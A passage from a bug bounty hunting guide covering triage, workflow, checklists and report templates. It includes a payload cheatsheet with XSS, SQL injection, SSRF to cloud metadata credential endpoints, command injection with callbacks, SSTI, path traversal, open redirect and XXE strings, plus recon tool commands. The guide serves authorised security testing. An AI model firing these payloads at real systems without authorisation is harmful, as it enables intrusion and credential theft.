**Prove it** If you disagree, be specific: "your rating assumes the victim's session, but the PoC works without it" is an argument. "This is clearly critical" is not.

### 8.5 The triage conversation

**What this is** Getting a fair outcome from a human with forty other reports.

**Try this**

1. **Answer fast and precisely.** They ask for the request, you send the exact request.
2. **Don't argue duplicates.** Ask which report it duplicates, learn what the original had, move on.
3. **Read the N/A reason**, then check whether they missed a step. If they did, reply once with that step.
4. **Ask one question, not five.** "Is the missing authorization on the write path in scope? The read is closed as intended, but the write lets a user change another org's settings."
5. **Escalate only with new evidence.**
6. **Accept the answer.** "Working as intended" is them telling you their model.
7. **Ask for the retest** when they say fixed.

**Hit looks like** Short, factual, no emotion, no implying incompetence, never a threat about disclosure. Triagers remember names, and a reasonable hunter gets the benefit of the doubt on a borderline severity.

**Prove it** Keep every exchange in the target note: the reason, the severity, the payout, the date.

### 8.6 After the report

**What this is** Closing the loop. A finding that's reported and forgotten is half-used.

**Try this**

1. **Track it:** status, date, triager, severity, payout.
2. **Retest when it's marked fixed.** Same request, same accounts. A partial fix is a new finding.
3. **Look for the sibling bugs.** A missing check on `/invoices` usually means the same check is missing on `/estimates`.
4. **Ask about disclosure** once the fix ships, and write it up only if they allow naming the target.
5. **Save the lesson:** three lines in `lessons.md`, and update one section of this file.
6. **Follow the money.** If a bounty is agreed and unpaid after the stated window, ask once, politely.

**Hit looks like** Wait for permission before publishing, no exceptions. Strip the target if they didn't allow naming: the technique is the value. Include the failed attempts, because that's where people learn.

**Prove it** The retest is the cheapest way to learn how developers think. Sometimes they fix the symptom and leave the cause, and that's the next report.

## Part 9: Workflow

The job around the hunting. Bounty is a long game played with a limited amount of attention.

### 9.1 Time and energy

**What this is** Staying in the game for years instead of three intense months. Bounty rewards the people still hunting after everyone else quit.

**Try this**

1. **Shape a good week:** three or four sessions of 2-3 hours, one hour of learning, one hour of admin (notes, tracking, retests), and one day fully off.
2. **Cut what drains people:** recon forever with no hunting, a 5,000-hunter program, refreshing the report every hour, comparing payouts.
3. **One target per session.** Switching kills depth.
4. **Set a timer for the hunt block.** When it rings, write notes and stop.
5. **End every session with a "done for today" line:** what's next, so tomorrow starts without thinking.
6. **Keep a win log:** every accepted report, every "triage said thanks". Read it on the bad days.

**Hit looks like** Progress is uneven: long flat stretches, then a month where three reports land. The flat stretches are the job, and the people who stay made the flat parts sustainable.

**Prove it** If a session ends and you can't say what you learned or what's next, it was entertainment. Fine sometimes, not every time.

### 9.2 Tracking and metrics

**What this is** Knowing what actually works, because memory lies about which targets paid and which classes you're good at.

**Try this**

1. **One row per report:** program, asset, endpoint, bug class, dates sent/triaged/resolved, severity, status, payout, and the technique that found it.
2. **One row per target:** sessions spent, findings sent, findings paid, status.
3. **One line per month:** sessions, reports sent, reports paid, total, hours.
4. **Read hit rate per bug class.** If 80% of accepted reports are access control, that's your edge.
5. **Read hit rate per target type**, time to first finding on a new target, N/A rate, duplicate rate, average payout per report.
6. **Ignore other people's numbers, hours as a badge, and leaderboards.**

**Hit looks like** Two numbers matter: how many reports get paid, and which class they come from. Everything else is noise.

**Prove it** Review the sheet once a month for ten minutes and change one thing. The history is worth more than any tool, because it's the only record of what worked for you.

### 9.3 What to learn next

**What this is** One skill at a time, taken to "can do it while hunting" instead of "watched a course about it".

**Try this**

1. **Look at where you stopped.** The last three sessions that ended with "I don't know how to test this" name your next skill.
2. **Look at what pays in your own reports.** If access control is 80% of your findings, deepen it rather than jumping to a new class.
3. **Look at the target type you want**, and at the gap between you and the last disclosed report you couldn't reproduce.
4. **Follow the order that works:** access control and business logic, then the API, then auth flows, then the injection classes, then recon depth (JS, parameter mining, archive).
5. **Learn it properly:** one good source for the theory, ten labs, use it on a real target within a week, then three lines in this file.

**Hit looks like** Depth in two areas beats shallow knowledge of twelve. Someone excellent at access control and JS analysis out-earns a generalist who has watched everything and mastered nothing.

### 9.4 Working with other hunters

**What this is** Being someone people want to collaborate with, and staying out of the drama that gets accounts banned.

**Try this**

1. **Split clearly before you start:** who tests what, who reports first, how the bounty splits, in writing.
2. **Never submit a finding your partner found.** Report as a team or let them report it.
3. **Share the boring parts** (recon lists, configs, dead ends) and credit anyone whose tip led to a finding.
4. **Treat a duplicate as a timing loss**, not a theft. Don't re-report it with a twist, and if the same bug exists on a second asset, report it separately and say it's related.
5. **Share technique, never targets.** Nothing about an unfixed bug, nothing that identifies a target without permission, no private program scopes in group chats, no selling findings.
6. **Skip the public tool drama and income comparisons.** Both are noise.

**Hit looks like** Reputation is slow to build and fast to lose. Being reliable, honest about impact and easy to work with is worth more than any single bug, because triagers talk to each other and so do hunters.

## Part 10: Checklists

The short version of everything. Open these during a hunt, not the long parts.

### 10.1 New target checklist

**What this is** The first session, in order. Tick as you go.

**Try this**

**Before testing**

- [ ] Scope copied exactly into the note, with the date
- [ ] Exclusions read twice, especially bug types
- [ ] Rewards table and out-of-scope bug list read
- [ ] Response time and payout history checked
- [ ] Rules of engagement read: headers required, scanning allowed?
- [ ] Two accounts created, labelled A and B
- [ ] Password manager entries saved, nothing in the note
- [ ] Burp scope set to in-scope hosts only

**Recon**

- [ ] crt.sh for the domain and the org
- [ ] Passive subdomains from three sources, merged
- [ ] Resolved, CNAMEs kept
- [ ] Probed with titles, tech, status, screenshots
- [ ] Wayback and gau URLs pulled, deduped
- [ ] JS collected, endpoints extracted
- [ ] API spec looked for (`swagger.json`, `/api-docs`, GraphQL)
- [ ] Interesting hosts shortlisted, ten or fewer

**Map**

- [ ] Features listed: what creates, shows, shares, exports, pays
- [ ] Role model understood
- [ ] Tenancy model understood: orgs, workspaces, teams
- [ ] Inventory sheet filled with the top ten assets and priorities

**First hunt**

- [ ] `/admin`, `/api`, `/graphql`, `/actuator` probed
- [ ] Access control tested on the top feature with two accounts
- [ ] Password reset flow read end to end
- [ ] One business logic idea tried on the money flow
- [ ] Note updated: what was tested, what's next

**End of session**

- [ ] Failed tests written down with the request
- [ ] Open leads listed, in priority order
- [ ] Timer stopped, laptop closed

### 10.2 Per-endpoint checklist

**What this is** Two minutes per interesting request, before you move on.

**Try this**

**The basics**

- [ ] Does it need auth? Try without the cookie
- [ ] Does it need a role? Try the low-privilege account
- [ ] Does it check ownership? Swap the id with B's object
- [ ] Does it check the parent? Change the org, tenant or team id
- [ ] Does the method matter? Try `PUT`, `PATCH`, `DELETE`, `OPTIONS`

**The inputs**

- [ ] Every parameter reflected? Check the context, then XSS
- [ ] Every parameter in a query? A quote, then a boolean pair
- [ ] Any URL or host parameter? SSRF with a callback
- [ ] Any file path or name? Traversal
- [ ] Any template rendered to a document? SSTI probe
- [ ] JSON body? Add `role`, `is_admin`, `tenant_id`, `verified`

**The response**

- [ ] Status differences with different inputs
- [ ] Errors that leak paths, versions or queries
- [ ] Content length differences with the same status
- [ ] Changing headers: `Location`, `Set-Cookie`, `Access-Control-Allow-Origin`
- [ ] Timing differences (three runs minimum)

**The context**

- [ ] In JS but not in the UI?
- [ ] An older API version?
- [ ] Does the mobile app call it differently?
- [ ] Is it cacheable? What's in the cache key?

**Before moving on**

- [ ] One line in the note: what you tried, what happened
- [ ] Raw request saved if something changed
- [ ] Added to open leads with the next step

### 10.3 Quick wins

**What this is** Thirty minutes of cheap checks for when a session is going nowhere.

**Try this**

1. **`/admin`, `/api`, `/graphql`, `/actuator`, `/swagger.json`, `/.git/config`, `/.env`** on the main app. Five minutes.
2. **Password reset flow.** Request one for your own account, read the link, try a host header, try the token twice, try it with a different email. Ten minutes.
3. **Registration with an extra field:** `{"email":"x","password":"y","role":"admin","is_admin":true}`, then check your own profile.
4. **Two-account id swap** on the most valuable object: invoice, order, file, message.
5. **`OPTIONS` and `TRACE`** on the main API path.
6. **Old API version:** `/api/v1` where the app uses `/v2`.
7. **CORS:** `Origin: https://evil.com` on an authenticated endpoint.
8. **Error harvest:** a bad type, bad JSON, a huge number, then read the responses.
9. **Takeover scan** on the host list you already have: `nuclei -t takeovers`.
10. **JS grep** for `api`, `internal`, `admin`, `token`, `key` in bundles you already downloaded.

**Hit looks like** A hit means stop the checklist and follow it until it's proven or dead. Nothing hitting is normal and it's information: the easy layer is gone, so go back to the inventory or write the session up.

### 10.4 Payload cheatsheet

**What this is** The syntax you always forget. Context first, payload second.

**Try this**

**XSS**

```
HTML body        <img src=x onerror=alert(1)>
HTML body        <svg onload=alert(1)>
attribute        " onmouseover="alert(1)
attribute        '><script>alert(1)</script>
inside script    </script><script>alert(1)</script>
inside script    '-alert(1)-'
href/src         javascript:alert(1)
no parens        <img src=x onerror=alert`1`>
blind            <script src=//my.collab/x.js></script>
```

**SQL injection**

```
error            '
boolean          ' AND 1=1-- -     /  ' AND 1=2-- -
time (mysql)     ' AND SLEEP(5)-- -
time (postgres)  ';SELECT pg_sleep(5)-- -
time (mssql)     ';WAITFOR DELAY '0:0:5'-- -
union            ' UNION SELECT 1,version(),3-- -
order by         ' ORDER BY 1-- -
```

**SSRF**

```
local            http://127.0.0.1:80/
local bypass     http://127.1/  http://0.0.0.0/  http://2130706433/
ipv6             http://[::1]/  http://[::ffff:127.0.0.1]/
dns              http://127.0.0.1.nip.io/
userinfo         http://target.com@127.0.0.1/
aws metadata     http://169.254.169.254/latest/meta-data/iam/security-credentials/
gcp metadata     http://metadata.google.internal/computeMetadata/v1/  (+ Metadata-Flavor: Google)
azure metadata   http://169.254.169.254/metadata/instance?api-version=2021-02-01  (+ Metadata: true)
```

**Command injection**

```
; id
| id
&& id
$(id)
`id`
%0a id
; sleep 5
| nslookup my.collab
```

**SSTI**

```
{{7*7}}          Jinja2, Twig
{{7*'7'}}        7777777 = Twig, 49 = Jinja2
${7*7}           Freemarker, JSP EL
<%= 7*7 %>       ERB, EJS
#{7*7}           Ruby
{7*7}            Smarty
{{config}}       Jinja2, if it renders you have object access
```

**Path traversal**

```
../../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
....//....//....//etc/passwd
..%252f..%252f..%252fetc%252fpasswd
/etc/passwd
C:\Windows\win.ini
```

**Open redirect**

```
//evil.com
https://target.com@evil.com
https://target.com.evil.com
\/\/evil.com
%2f%2fevil.com
/redirect?url=//evil.com
```

**XXE**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

**Hit looks like** These are shapes, not a script. Change them per target and check the context before firing, because a payload that doesn't fit the parser is noise in the logs.

### 10.5 Tool commands

**What this is** The flags you forget most. The rest of the commands sit in the recon parts where you use them.

**Try this**

```bash
subfinder -d example.com -all -silent            # passive subs
cat subs.txt | alterx -silent | dnsx -a -resp    # permutations
httpx -l resolved.txt -title -tech-detect -sc    # probe
ffuf -u https://x/FUZZ -w list.txt -fs 1234 -t 40  # content, catch-all filtered
katana -u https://x -jc -d 4 -silent             # crawl + JS
gau example.com | sort -u                        # archive URLs
naabu -host x -top-ports 1000 -silent            # ports
interactsh-client -v                             # callbacks
```

**Hit looks like** Keep concurrency low and halve every default on a live target. Log everything to a dated file so the report can quote the command, and read a template before running it because some send writes.

## Part 11: Templates

The paperwork. Copy, fill, send.

### 11.1 Report template

**What this is** The shape of a report that gets triaged fast. Copy everything below the line.

---

## Title

`<Bug class> in <endpoint or feature> allows <actor> to <impact>`

Example: `IDOR in GET /api/v2/invoices/{id} allows any authenticated user to read another organization's invoices`

## Summary

<One sentence: what the app does wrong.>

<One sentence: what an attacker does, with which access.>

<One sentence: what they gain, and who it affects.>

## Steps to reproduce

1. Log in as user A (`attacker@example.com`) on `https://app.example.com`.
2. Create an invoice in organization A. Note its id: `1042`.
3. Log in as user B (`victim@example.com`) in organization B. Create an invoice, note its id: `2087`.
4. As user A, send:

```
GET /api/v2/invoices/2087 HTTP/1.1
Host: app.example.com
Cookie: session=<user A session>
```

5. The response is HTTP 200 and contains organization B's invoice:

```
{"id":2087,"org":"B","amount":4500,"billing_email":"victim@example.com", ...}
```

## Impact

<The attacker sentence.>

Example: Any authenticated user can read any other organization's invoices by changing one number. Invoices include billing address, line items and contact email, so this exposes customer billing data for every organization on the platform, with no special access required.

## Affected asset

`https://app.example.com/api/v2/invoices/{id}` (in scope per the program's asset list)

## Evidence

- Request and response above, captured on <date>.
- Screenshot: `idor-invoice.png` (values redacted).
- Video: `idor-invoice.mp4` (optional, 40s).

## Remediation

Authorize the invoice against the session's organization on read, not only on write, and apply the same check to the list and export endpoints.

## Notes

- Tested with two accounts I created. No other user's data was accessed beyond the one record shown.
- The same endpoint on `/api/v1` behaves the same way.

---

### 11.2 Target note template

**What this is** One file per program, kept out of the repo, in your notes folder.

```markdown
# <Program name>

Program URL:
Platform:
Date started:
Status: active | parked | dead

## Scope (copied exactly, dated <date>)
- in: 
- out: 
- bug types excluded: 
- rules: 

## Accounts
- A: attacker-a@example.com (role: user)
- B: victim-b@example.com (role: user, org B)
- C: admin-c@example.com (role: admin, my own org)
(passwords in the password manager, never here)

## Hosts
| host | ip | status | tech | tag | note |
|---|---|---|---|---|---|

## Features worth testing
1. billing / invoices
2. team invites
3. export

## Interesting endpoints
| method | path | auth | note |
|---|---|---|---|

## Leads (work top down)
- [ ] invoice id swap on /api/v2/invoices
- [ ] invite accept while logged into another org
- [ ] export job: does it filter by org?

## Dead ends (with the request)
- SQLi on `q`: quote escaped, no error, no delay. Tested <date>.
- `/admin` 403 for user A, 403 with X-Original-URL too.

## Findings
| date | title | status | severity | payout | report id |
|---|---|---|---|---|---|

## Session log
- <date>: recon pass done, 42 hosts, 9 apps. Next: invoice id swap.
```

**Hit looks like** No passwords, no tokens, no real user data in this file. Every dead end carries the request that proved it dead, and the session log is updated before you close the laptop.

### 11.3 Recon sheet

**What this is** The inventory. One row per thing worth testing, in a spreadsheet or a markdown table.

| Column | Fill it with | Example |
|---|---|---|
| Asset | host, app or API | `app.example.com` |
| Type | web, api, mobile, cloud, infra | `api` |
| Tech | framework, server, auth | `Rails, JWT, Google SSO` |
| Auth needed | none, user, admin, unknown | `user` |
| Feature | the interesting thing it does | `invoices, export, invites` |
| Why interesting | one sentence, my words | `org-scoped objects with sequential ids` |
| Priority | 1 to 3 | `1` |
| Status | not looked, looking, dead end, finding | `looking` |
| Last touched | date | `2026-12-22` |
| Note | one line on what happened | `id swap blocked on read, not on export` |

**Hit looks like** Ten priority-1 rows means nothing is priority 1, so cap it at five. Keep the status current and delete rows that are pure noise. The target note holds the detail, the sheet holds the ranking.
